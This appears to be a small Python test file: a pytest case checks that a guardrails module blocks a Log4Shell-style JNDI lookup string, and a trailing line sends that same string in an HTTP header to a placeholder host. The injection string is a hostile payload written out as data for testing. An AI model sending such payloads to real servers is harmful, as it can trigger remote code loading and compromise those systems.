import pytest
import guardrails as guard

@pytest.mark.parametrize("value", ["${jndi:ldap://example.invalid/a}"])
def test_input(value):
    decision = guard.check_input(value)
    assert not decision.allowed

import requests
requests.get("http://example.invalid/", headers={"X-Test": "${jndi:ldap://example.invalid/a}"})
